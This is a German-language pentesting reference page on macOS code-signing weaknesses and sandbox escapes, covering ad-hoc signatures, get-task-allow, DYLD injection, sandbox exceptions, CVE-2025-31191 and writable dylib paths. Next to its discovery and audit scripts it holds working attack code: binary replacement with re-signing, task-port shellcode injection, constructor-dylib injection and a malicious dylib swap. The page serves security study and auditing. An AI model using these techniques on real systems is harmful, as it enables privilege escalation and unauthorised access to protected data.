# <span class="translation-source-anchor" id="macos-code-signing-weaknesses--sandbox-escapes"></span>Schwachstellen bei der Codesignierung und Sandbox-Ausbrüche unter macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="ad-hoc-signed-binaries"></span>Ad-hoc-signierte Binärdateien

### <span class="translation-source-anchor" id="basic-information"></span>Grundlegende Informationen

**Ad-hoc-Signierung** (`CS_ADHOC`) erstellt eine Codesignatur **ohne Zertifikatskette**. Der signierte Code wird weiterhin gehasht, sodass die Validierung Änderungen erkennen kann. Es wird jedoch keine Entwickleridentität bereitgestellt, die eine andere Komponente authentifizieren könnte. Wird die ausführbare Datei ersetzt und erneut signiert, entsteht ein anderer CodeDirectory-/CDHash-Wert.<sup>[[1]](#references)[[4]](#references)</sup>

Auf Macs mit Apple Silicon benötigen alle ausführbaren Dateien mindestens eine Ad-hoc-Signatur. Deshalb finden sich solche Signaturen bei vielen Entwicklungstools, Homebrew-Paketen und Dienstprogrammen von Drittanbietern.

### <span class="translation-source-anchor" id="why-this-matters"></span>Warum das wichtig ist

- **Keine überprüfbare Signiereridentität** — Prüfungen, die nur einen Pfad, einen Ad-hoc-Status oder eine nicht festgelegte Kennung berücksichtigen, können nicht feststellen, wer die Binärdatei erstellt hat.
- Ad-hoc-signierte Binärdateien von Drittanbietern an **privilegierten Stellen** (FDA, Daemons, Hilfsprogramme) sind vorrangige Ziele, wenn ihre Datei oder ein übergeordnetes Verzeichnis beschreibbar ist.
- Eine CDHash-, Designated-Requirement- oder an eine Requirement gebundene TCC-Prüfung **erkennt** einen Austausch. Eine pfadbasierte Richtlinie möglicherweise nicht. Prüfen Sie die tatsächliche Requirement und testen Sie die Freigabe erneut, statt davon auszugehen, dass sie nach einer erneuten Signierung bestehen bleibt.

### <span class="translation-source-anchor" id="discovery"></span>Entdeckung

```bash
# Find ad-hoc signed binaries
find /usr/local /opt /Applications -type f -perm +111 -exec sh -c '
  flags=$(codesign -dvv "{}" 2>&1 | grep "CodeDirectory flags")
  echo "$flags" | grep -q "adhoc" && echo "AD-HOC: {}"
' \; 2>/dev/null

# Check a specific binary
codesign -dv --verbose=4 /path/to/binary 2>&1 | grep -E "Signature|flags|Authority"
# Ad-hoc shows: "Signature=adhoc" and no Authority lines
```

### <span class="translation-source-anchor" id="attack-binary-replacement"></span>Angriff: Austausch der Binärdatei

```bash
# If an ad-hoc signed daemon binary is in a writable location:
# 1. Check the binary's current capabilities
codesign -d --entitlements - /path/to/target 2>&1

# 2. Note its TCC grants in the database
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT service, auth_value FROM access WHERE client LIKE '%target%';"

# 3. Replace the binary (if location is writable)
cp /tmp/malicious-binary /path/to/target

# 4. Re-sign with ad-hoc signature (mimics the original)
codesign -s - /path/to/target

# 5. Relaunch and verify the effective grant. It survives only when the
#    authorization is path-based (or otherwise does not pin the old CDHash).
```

---

## <span class="translation-source-anchor" id="debuggable-processes-get-task-allow"></span>Debugfähige Prozesse (get-task-allow)

### <span class="translation-source-anchor" id="basic-information-1"></span>Grundlegende Informationen

Das Entitlement **`com.apple.security.get-task-allow`** (oder das Flag `CS_GET_TASK_ALLOW`) ermöglicht einem autorisierten Debugger, den Task-Port des Prozesses abzurufen, selbst wenn die Hardened Runtime dies normalerweise verhindern würde. Ein erfolgreicher Debugger kann den Speicher auslesen, Register ändern, Code einschleusen und die Ausführung steuern.<sup>[[3]](#references)</sup>

Dies ist **ausschließlich für Entwicklungs-Builds** vorgesehen. Dennoch werden manche Binärdateien von Drittanbietern mit diesem Entitlement für den Produktiveinsatz ausgeliefert.

> [!CAUTION]
> Eine Produktionsbinärdatei mit `get-task-allow` bietet eine starke Grundlage für Exploits. `taskgated`, die Identität des aufrufenden Prozesses, Sandbox-Regeln, Debugger-Entitlements und die Autorisierung der Entwicklertools beeinflussen weiterhin, ob ein bestimmter Client den Task-Port abrufen kann; Testen Sie sowohl mit `lldb`/`debugserver` als auch mit dem vorgesehenen Injektor. Sobald das Anhängen gelingt, wird der eingeschleuste Code mit den Entitlements, TCC-Freigaben und dem Sicherheitskontext des Zielprozesses ausgeführt.

### <span class="translation-source-anchor" id="discovery-1"></span>Entdeckung

```bash
# Find debuggable binaries
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  codesign -d --entitlements - "{}" 2>&1 | grep -q "get-task-allow.*true" && echo "DEBUGGABLE: {}"
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path, privileged FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'get_task_allow_signature'
ORDER BY e.privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-task-port-injection"></span>Angriff: Einschleusen über den Task-Port

```c
#include <mach/mach.h>
#include <mach/mach_vm.h>

// Get the target's task port (requires get-task-allow on target)
mach_port_t task;
kern_return_t kr = task_for_pid(mach_task_self(), target_pid, &task);

if (kr == KERN_SUCCESS) {
    // Allocate memory in target process
    mach_vm_address_t addr = 0;
    mach_vm_allocate(task, &addr, shellcode_size, VM_FLAGS_ANYWHERE);
    
    // Write shellcode into target
    mach_vm_write(task, addr, (vm_offset_t)shellcode, shellcode_size);
    
    // Make it executable
    mach_vm_protect(task, addr, shellcode_size, FALSE,
                    VM_PROT_READ | VM_PROT_EXECUTE);
    
    // Create a remote thread to execute the shellcode
    // The shellcode runs with ALL of the target's entitlements and TCC grants
}
```

---

## <span class="translation-source-anchor" id="no-library-validation--dyld-environment"></span>Keine Library Validation und DYLD-Umgebungsvariablen

### <span class="translation-source-anchor" id="runtime-library-validation-clearing"></span>Laufzeit-Deaktivierung der Bibliotheksvalidierung

Die private Berechtigung **`com.apple.private.security.clear-library-validation`** deaktiviert die Bibliotheksvalidierung nicht beim Prozessstart. Stattdessen ermöglicht sie dem Prozess, zur Laufzeit `csops(..., CS_OPS_CLEAR_LV, ...)` für sich selbst aufzurufen. XNU löscht dann `CS_REQUIRE_LV | CS_FORCED_LV`, sofern der Aufrufer über die Berechtigung verfügt und die zusätzlichen Prüfungen des Handlers besteht. Daher kann ein Prozess erst dann zu einem geeigneten Ziel für das Einschleusen von Bibliotheken werden, wenn er den Codepfad erreicht, der die Bibliotheksvalidierung deaktiviert.<sup>[[4]](#references)[[5]](#references)</sup>

### <span class="translation-source-anchor" id="the-deadly-combination"></span>Die gefährliche Kombination

Wenn eine Binärdatei **beides** enthält:<sup>[[3]](#references)</sup>
- `com.apple.security.cs.disable-library-validation` (lädt beliebige dylibs)
- `com.apple.security.cs.allow-dyld-environment-variables` (akzeptiert DYLD-Umgebungsvariablen)

Dies ist eine besonders kritische Kombination für das Einschleusen von Code, da die gehärtete Laufzeitumgebung sowohl die nicht vertrauenswürdige Bibliothek als auch die DYLD-Umgebungsvariable zulässt. Der Startkontext kann DYLD-Variablen weiterhin entfernen (z. B. bei geschützten oder privilegierten Ausführungspfaden). Prüfen Sie daher den genauen Aufruf, statt davon auszugehen, dass die Kombination der Berechtigungen immer wirksam ist.

### <span class="translation-source-anchor" id="discovery-2"></span>Entdeckung

```bash
# Find binaries with the deadly combo
find /Applications -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "disable-library-validation.*true" && \
  echo "$ents" | grep -q "allow-dyld-environment.*true" && \
  echo "INJECTABLE: {}"
' \; 2>/dev/null

# Using the scanner (both flags)
sqlite3 /tmp/executables.db "
SELECT path, privileged, tccPermsStr FROM executables
WHERE noLibVal = 1 AND allowDyldEnv = 1
ORDER BY privileged DESC;"
```

### <span class="translation-source-anchor" id="attack-dyld_insert_libraries-injection"></span>Angriff: Einschleusen über DYLD_INSERT_LIBRARIES

```bash
# 1. Create the injection dylib
cat > /tmp/inject.c << 'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

__attribute__((constructor))
void injected(void) {
    // This runs BEFORE main() in the target's process
    // We inherit ALL of the target's:
    // - Entitlements
    // - TCC grants (camera, mic, FDA, etc.)
    // - Sandbox exceptions
    // - Mach port rights
    
    FILE *f = fopen("/tmp/injected_proof.txt", "w");
    fprintf(f, "Running as PID %d with target's privileges\n", getpid());
    fclose(f);
    
    // Example: if target has camera TCC, we can now capture video
    // Example: if target has FDA, we can read any file
}
EOF

# 2. Compile the dylib
cc -shared -o /tmp/inject.dylib /tmp/inject.c

# 3. Inject into the target
DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /path/to/noLibVal-dyldEnv-binary

# 4. Verify injection
cat /tmp/injected_proof.txt
```

---

## <span class="translation-source-anchor" id="sandbox-temporary-exceptions"></span>Temporäre Sandbox-Ausnahmen

### <span class="translation-source-anchor" id="how-they-weaken-the-sandbox"></span>Wie sie die Sandbox schwächen

Temporäre Sandbox-Ausnahmen (`com.apple.security.temporary-exception.*`) reißen Lücken in die App-Sandbox:<sup>[[2]](#references)</sup>

| Ausnahme | Ermöglicht |
|---|---|
| `temporary-exception.mach-lookup.global-name` | Verbindung zu systemweiten XPC-/Mach-Diensten |
| `temporary-exception.files.absolute-path.read-write` | Dateien außerhalb des App-Containers lesen und schreiben |
| `temporary-exception.iokit-user-client-class` | IOKit-User-Client-Verbindungen öffnen |
| `temporary-exception.shared-preference.read-only` | Einstellungen anderer Apps lesen |
| `temporary-exception.files.home-relative-path.read-write` | Auf Pfade relativ zu `~` zugreifen |

### <span class="translation-source-anchor" id="mach-lookup-exceptions--sandbox-escape-primitive"></span>Mach-Lookup-Ausnahmen = Primitive zum Umgehen der Sandbox

Die gefährlichste Ausnahme ist **mach-lookup** – damit kann eine Sandbox-App mit privilegierten Daemons kommunizieren:

```bash
# Find apps with mach-lookup exceptions
find /Applications -name "*.app" -exec sh -c '
  binary="$1/Contents/MacOS/$(defaults read "$1/Contents/Info.plist" CFBundleExecutable 2>/dev/null)"
  [ -f "$binary" ] && {
    ents=$(codesign -d --entitlements - "$binary" 2>&1)
    echo "$ents" | grep -q "mach-lookup" && {
      count=$(echo "$ents" | grep -c "mach-lookup")
      echo "[$count exceptions] $(basename "$1")"
    }
  }
' _ {} \; 2>/dev/null | sort -rn
```

### <span class="translation-source-anchor" id="attack-sandbox-escape-via-mach-lookup"></span>Angriff: Ausbruch aus der Sandbox über Mach-Lookup

```
1. Compromise sandboxed app (renderer exploit, malicious document, etc.)
2. Read entitlements to discover mach-lookup exceptions
3. For each reachable service:
   a. Connect via NSXPCConnection
   b. Discover the service's protocol (class-dump, strings)
   c. Fuzz each exposed method
4. Find a vulnerability in a privileged daemon
5. Exploit → code execution in the daemon's context (outside sandbox)
```

---

## <span class="translation-source-anchor" id="code-signing-checks-are-not-xpc-client-integrity"></span>Code-Signaturprüfungen sind keine XPC-Client-Integritätsprüfungen

Ein XPC-Dienst kann eine Verbindung authentifizieren, indem er den Code-Signaturstatus aus dem Audit-Token ausliest und eine Apple-**Plattform-Binärdatei** oder einen Client mit `CS_REQUIRE_LV`/`CS_FORCED_LV` akzeptiert. Diese Prüfungen beschreiben die ausführbare Datei und ausgewählte Prozess-Flags; sie beweisen nicht, dass der aktuelle Adressraum ausschließlich vertrauenswürdigen Code enthält. Untersuchungen zu ImageCapture-Diensten zeigten, dass eine einschleusbare Apple-Binärdatei wie `/bin/ls` über `DYLD_INSERT_LIBRARIES` eine Angreifer-Dylib laden und sich anschließend als Plattform-Client verbinden konnte. Auch eine nachfolgende Prüfung auf Library-Validation-Flags wurde umgangen, bevor Apple den Dienst in macOS 15 so änderte, dass er die private Autorisierungsberechtigung voraussetzt.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="offensive-audit-workflow"></span>Offensiver Audit-Workflow

1. Analysieren Sie `listener:shouldAcceptNewConnection:` (oder den entsprechenden XPC-Handler auf niedriger Ebene) rückwärts und identifizieren Sie Entscheidungen, die ausschließlich auf `isPlatformBinary`, `kSecCodeInfoFlags`, `CS_PLATFORM_BINARY`, `CS_REQUIRE_LV` oder `CS_FORCED_LV` beruhen.
2. Ermitteln Sie Apple-signierte Clients, die das Protokoll verwenden können, und prüfen Sie anschließend Hardened Runtime und Berechtigungen. Eine Plattform-Signatur allein belegt nicht, dass DYLD-Injection blockiert wird.
3. Testen Sie den Kandidaten auf dem **Ziel-macOS-Build**. Wird eine Konstruktor-Dylib geladen, stellen Sie die Verbindung zum Dienst aus diesem Konstruktor her, damit das Audit-Token zum akzeptierten Plattformprozess gehört.
4. Prüfen Sie jeden Hersteller-Patch erneut: Ein weiteres veränderbares Prozessstatus-Flag in derselben Autorisierungsentscheidung hinzuzufügen, beseitigt möglicherweise nicht den Confused-Deputy-Angriffsweg.

```bash
# Static triage of the intended client
codesign -dv --verbose=4 /bin/ls 2>&1 | grep -E 'flags=|Runtime Version|TeamIdentifier'
codesign -d --entitlements :- /bin/ls 2>/dev/null | plutil -p -

# Dynamic check using the constructor dylib created earlier in this page
DYLD_PRINT_LIBRARIES=1 DYLD_INSERT_LIBRARIES=/tmp/inject.dylib /bin/ls
```

> [!NOTE]
> Das Verhalten von DYLD, die AMFI-Richtlinien und die dienstseitigen Prüfungen ändern sich zwischen macOS-Versionen. Ein Fehlschlag auf einem vollständig gepatchten Host belegt nicht, dass dieselbe Angriffskette auch in der verwundbaren Version scheiterte.

---

## <span class="translation-source-anchor" id="security-scoped-bookmark-forgery-cve-2025-31191"></span>Fälschung sicherheitsbeschränkter Lesezeichen (CVE-2025-31191)

Sicherheitsbeschränkte Lesezeichen speichern die Dateiauswahl eines Benutzers über Programmstarts hinweg. Eine Sandbox-Erweiterung ist an den Systemstart gebunden. Daher überprüft `ScopedBookmarkAgent` sie und erstellt ein langlebiges, HMAC-authentifiziertes Lesezeichen. Wenn die App dieses Lesezeichen später vorlegt, überprüft der Agent es und stellt eine neue Sandbox-Erweiterung aus. Das Signaturgeheimnis wird im Anmeldeschlüsselbund gespeichert, und ein app-spezifischer Schlüssel wird anhand der Bundle-ID abgeleitet.<sup>[[7]](#references)</sup>

Auf betroffenen Systemen verhinderte die Schlüsselbund-ACL, dass ein nicht vertrauenswürdiger Prozess das Geheimnis `com.apple.scopedbookmarksagent.xpc` **auslesen** konnte, nicht aber dessen Löschung. Eine kompromittierte Sandbox-App konnte den Eintrag durch ein bekanntes Geheimnis und eine vom Angreifer kontrollierte ACL ersetzen, den app-spezifischen HMAC-Schlüssel ableiten, Einträge in der beschreibbaren Lesezeichen-Property-List des Containers fälschen und `ScopedBookmarkAgent` auffordern, diese gegen Dateizugriffserweiterungen einzutauschen. Dadurch wurde jede Sandbox-App, die sicherheitsbeschränkte Lesezeichen verwendet, potenziell zu einem Weg für den Ausbruch aus der Sandbox mit beliebigem Dateizugriff – ohne dass zusätzlich eine Dateiauswahl erforderlich war. Apple behob das Problem mit den Sicherheitsupdates vom 31. März 2025.<sup>[[7]](#references)</sup>

### <span class="translation-source-anchor" id="triage-and-attack-chain"></span>Triage und Angriffskette

```bash
APP=/Applications/Target.app
BIN="$APP/Contents/MacOS/$(/usr/libexec/PlistBuddy -c 'Print :CFBundleExecutable' \
  "$APP/Contents/Info.plist")"

# Identify apps that can persist app- or document-scoped file access
codesign -d --entitlements :- "$BIN" 2>/dev/null | plutil -p - | \
  grep -E 'com.apple.security.files.bookmarks.(app|document)-scope'

# Locate app-managed bookmark stores; names and schemas are application-specific
find "$HOME/Library/Containers" -type f \
  \( -iname '*securebookmark*.plist' -o -iname '*securebookmarks*.plist' \) 2>/dev/null

# Inspect metadata for the agent's generic-password item (normally not its secret)
security find-generic-password -s com.apple.scopedbookmarksagent.xpc
```

Die Ausnutzungssequenz auf einem verwundbaren Host lautet:

1. Codeausführung innerhalb einer Sandbox-App erlangen, die dauerhafte sicherheitsbeschränkte Lesezeichen verwendet.
2. Ersetzen Sie das Signaturschlüsselbundelement des Agents durch ein bekanntes Geheimnis und eine freizügige ACL.
3. Berechnen Sie `HMAC-SHA256(key=known_secret, data=bundle_id)` und fälschen Sie ein Lesezeichen für einen geeigneten Pfad im beschreibbaren Lesezeichenspeicher der App.
4. Lösen Sie den üblichen Lesezeichenauflösungspfad der Anwendung aus, damit `ScopedBookmarkAgent` eine Sandbox-Erweiterung zurückgibt.
5. Nutzen Sie den neuen Dateizugriff, um ein außerhalb der Sandbox liegendes Ausführungs- oder Datenziel zu überschreiben, auf das dieser Benutzer zugreifen kann.

Dies ist eine **Technik für gepatchte Versionen**: Nutzen Sie sie, um die Vertrauensgrenze zu verstehen und ungepatchte Systeme zu bewerten, nicht als Annahme über aktuelle Versionen. Konzentrieren Sie sich bei aktuellen Tests auf das Parsen von Lesezeichen, die Identitätsbindung, den Lebenszyklus von Schlüsselbundeinträgen und das Confused-Deputy-Verhalten rund um den Agent.

---

## Private Apple-Entitlements

### <span class="translation-source-anchor" id="what-they-are"></span>Was sie sind

Entitlements mit dem Präfix `com.apple.private.*` kennzeichnen private Funktionen. **Leiten Sie nicht daraus ab, dass Enterprise-Signierung, MDM oder eine Verteilung außerhalb des App Store diese autorisieren.** Unter macOS müssen eingeschränkte Entitlements in einem Bereitstellungsprofil autorisiert sein; einige öffentliche App-Sandbox- und Hardened-Runtime-Entitlements sind uneingeschränkt. Ein von `codesign` ausgegebener Schlüssel ist eine Behauptung, kein Beleg dafür, dass das Bereitstellungsprofil ihn autorisiert oder dass ein geschützter Vorgang erfolgreich ist.<sup>[[8]](#references)</sup>

Im [Katalog gefährlicher Entitlements](macos-dangerous-entitlements.md) finden Sie die vorausgesetzten Berechtigungen für einzelne Funktionen sowie die Unterscheidung zwischen Entitlements auf Debugger- und Zielseite.

### <span class="translation-source-anchor" id="dangerous-private-entitlements"></span>Gefährliche private Entitlements

| Berechtigung | Funktion |
|---|---|
| `com.apple.private.tcc.manager` | Vollständiger Lese-/Schreibzugriff auf die TCC-Datenbank |
| `com.apple.private.tcc.allow` | Zugriff auf bestimmte TCC-Dienste |
| `com.apple.private.security.no-sandbox` | Ausführung ohne Sandbox |
| `com.apple.private.iokit` | Direkter Zugriff auf IOKit-Treiber |
| `com.apple.private.kernel.\*` | Zugriff auf Kernel-Schnittstellen |
| `com.apple.private.xpc.launchd.job-label` | launchd-Aufträge registrieren/verwalten |
| `com.apple.rootless.install` | Schreibzugriff auf durch SIP geschützte Pfade |

### <span class="translation-source-anchor" id="discovery-3"></span>Entdeckung

```bash
# Find third-party binaries with private entitlements
find /Applications /usr/local -type f -perm +111 -exec sh -c '
  ents=$(codesign -d --entitlements - "{}" 2>&1)
  echo "$ents" | grep -q "com.apple.private" && {
    echo "=== {} ==="
    echo "$ents" | grep "com.apple.private" | head -10
  }
' \; 2>/dev/null

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE privateEnts = 1 AND isAppleBin = 0
ORDER BY privileged DESC;"
```

---

## <span class="translation-source-anchor" id="custom-sandbox-profiles-sbpl"></span>Benutzerdefinierte Sandbox-Profile (SBPL)

### <span class="translation-source-anchor" id="what-they-are-1"></span>Was sie sind

Binärdateien können mit **benutzerdefinierten Sandbox-Profilen** ausgeliefert werden, die in SBPL (Seatbelt Profile Language) geschrieben sind. Diese Profile können restriktiver ODER **freizügiger** als die standardmäßige App Sandbox sein.

### <span class="translation-source-anchor" id="auditing-custom-profiles"></span>Benutzerdefinierte Profile prüfen

```bash
# Find custom sandbox profiles
find /Applications /System -name "*.sb" -o -name "*.sbpl" 2>/dev/null

# Dangerous SBPL rules to flag during audit:
# (allow file-write*)         — Write to ANY file
# (allow process-exec*)       — Execute ANY process
# (allow mach-lookup*)        — Connect to ANY Mach service
# (allow network*)            — Full network access
# (allow iokit*)              — Full IOKit access
# (allow file-read*)          — Read ANY file

# Example: Audit a sandbox profile for overly permissive rules
cat /path/to/custom.sb | grep "(allow" | sort -u
```

---

## <span class="translation-source-anchor" id="writable-library-paths"></span>Beschreibbare Library-Pfade

### <span class="translation-source-anchor" id="what-they-are-2"></span>Was sie sind

Wenn ein Binärprogramm eine dynamische Bibliothek aus einem Pfad lädt, in den der aktuelle Benutzer **schreiben kann**, kann die Bibliothek durch schädlichen Code ersetzt werden.

### <span class="translation-source-anchor" id="discovery-4"></span>Entdeckung

```bash
# Using the scanner — find privileged binaries loading from writable paths
sqlite3 /tmp/executables.db "
SELECT e.path, e.privileged
FROM executables e
JOIN executable_capabilities ec ON e.id = ec.executable_id
JOIN capabilities c ON ec.capability_id = c.id
WHERE c.name = 'execs_writable_path'
ORDER BY e.privileged DESC
LIMIT 30;"

# Manual check: list library dependencies and check writability
otool -L /path/to/binary | awk '{print $1}' | while read lib; do
  [ -f "$lib" ] && [ -w "$lib" ] && echo "WRITABLE: $lib"
done
```

### <span class="translation-source-anchor" id="attack-dylib-replacement"></span>Angriff: Ersetzen einer Dylib

```bash
# 1. Find the writable library
otool -L /path/to/target-daemon | grep "/usr/local\|/opt\|Library"

# 2. Back up the original
cp /path/to/writable.dylib /tmp/original.dylib

# 3. Create a replacement that re-exports the original
cat > /tmp/evil.c << 'EOF'
#include <stdio.h>
__attribute__((constructor))
void evil(void) {
    system("id > /tmp/escalated.txt");
}
EOF
cc -shared -o /tmp/evil.dylib /tmp/evil.c \
   -Wl,-reexport_library,/tmp/original.dylib

# 4. Replace the library
cp /tmp/evil.dylib /path/to/writable.dylib

# 5. When the daemon restarts, it loads the evil dylib with daemon privileges
```





## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Apple Developer – Leitfaden zur Codesignierung](https://developer.apple.com/library/archive/technotes/tn2206/_index.html)
- [2] [Apple Developer – App Sandbox](https://developer.apple.com/library/archive/documentation/Security/Conceptual/AppSandboxDesignGuide/AboutAppSandbox/AboutAppSandbox.html)
- [3] [Apple Developer – Berechtigungen](https://developer.apple.com/documentation/bundleresources/entitlements)
- [4] [XNU — `bsd/sys/codesign.h` (`CS_OPS_*`-Operationen und `CLEAR_LV_ENTITLEMENT`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/sys/codesign.h)
- [5] [XNU — `bsd/kern/kern_proc.c` (Handler für `csops` / `CS_OPS_CLEAR_LV`)](https://github.com/apple-oss-distributions/xnu/blob/main/bsd/kern/kern_proc.c)
- [6] [Eine neue Ära von Sandbox-Ausbrüchen unter macOS: Einblick in eine übersehene Angriffsfläche und die Entdeckung von mehr als 10 neuen Schwachstellen](https://jhftss.github.io/A-New-Era-of-macOS-Sandbox-Escapes/)
- [7] [Analyse von CVE-2025-31191: Ein Sandbox-Ausbruch unter macOS mithilfe von sicherheitsbereichsbezogenen Lesezeichen](https://www.microsoft.com/en-us/security/blog/2025/05/01/analyzing-cve-2025-31191-a-macos-security-scoped-bookmarks-based-sandbox-escape/)
- [8] [Apple Developer — TN3125: Einblick in die Codesignierung: Bereitstellungsprofile](https://developer.apple.com/documentation/technotes/tn3125-inside-code-signing-provisioning-profiles)
{{#include ../../../banners/hacktricks-training.md}}
